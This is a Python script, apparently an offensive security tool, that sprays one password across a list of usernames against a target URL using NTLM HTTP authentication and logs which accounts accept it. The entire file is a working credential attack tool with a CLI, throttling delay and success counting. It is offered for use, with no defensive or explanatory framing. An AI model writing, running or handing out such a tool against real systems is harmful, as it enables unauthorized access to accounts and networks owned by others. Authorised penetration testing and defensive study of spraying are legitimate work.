import argparse
import requests
from getpass import getpass
from requests_ntlm import HttpNtlmAuth
import time
import logging
from typing import List

#Basic loggin setup
logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")


class PasswordSprayer:
    HTTP_AUTH_SUCCESS_CODE = 200
    HTTP_AUTH_FAILED_CODE =  401


    def __init__(self, users: List[str], fqdn: str, verbose: bool, delay: float = 1.0, timeout: float=10.0):
        
        self.users = users
        self.fqdn = fqdn
        self.verbose = verbose
        self.timeout = timeout
        self.delay = delay

    def password_spray(self, password: str, url: str) -> int:
        logging.info("Starting password spray: url=%s, password=[HIDDEN]",url)
        valid_count = 0

        for user in self.users:
            ntlm_user = f"{self.fqdn}\\{user}"
            try:
                auth = HttpNtlmAuth(ntlm_user, password)
                response = requests.get(url, auth=auth, timeout=self.timeout)
            except requests.RequestException as e:
                logging.warning("Request for user %s failed: %s", user, e)
                time.sleep(self.delay)
                continue

            if response.status_code == self.HTTP_AUTH_SUCCESS_CODE:
                logging.info("[+] Valid credentials: %s : <password>",ntlm_user)
                valid_count += 1 
            else:
                if self.verbose:
                    if response.status_code == self.HTTP_AUTH_FAILED_CODE:
                        logging.debug("[-] Failed login for %s (401 unautharized)",user)
                    else:
                        logging.debug("[-] Unexpected status %s for %s", response.status_code,user)
            
            time.sleep(self.delay)
        logging.info("Password spray completed: %d valid credentials found", valid_count)
        return valid_count  






def load_users(path: str) -> List[str]:
    with open(path,"r", encoding="utf-8") as f:
        return [line.strip() for line in f if line.strip()]

def main():
    parser = argparse.ArgumentParser(description="simple ntlm password sprayer")
    parser.add_argument("--url",required=True, help="Target url")
    parser.add_argument("--fqdn",required=True,help="Domain of the network")
    parser.add_argument("--users",required=True,help="file with usernames")
    parser.add_argument("--password",help="password to try")
    parser.add_argument("--delay",type=float,default=1.0,help="delay between requests")
    parser.add_argument("-timeout", type=float,default=10.0,help="timeout in seconds")
    args = parser.parse_args()

    password = args.password or getpass("password to spray: ")
    users = load_users(args.users)

    sprayer = PasswordSprayer(users=users, fqdn=args.fqdn, verbose=True, delay=args.delay, timeout=args.timeout)
    sprayer.password_spray(password,args.url)


if __name__ == "__main__":
    main()
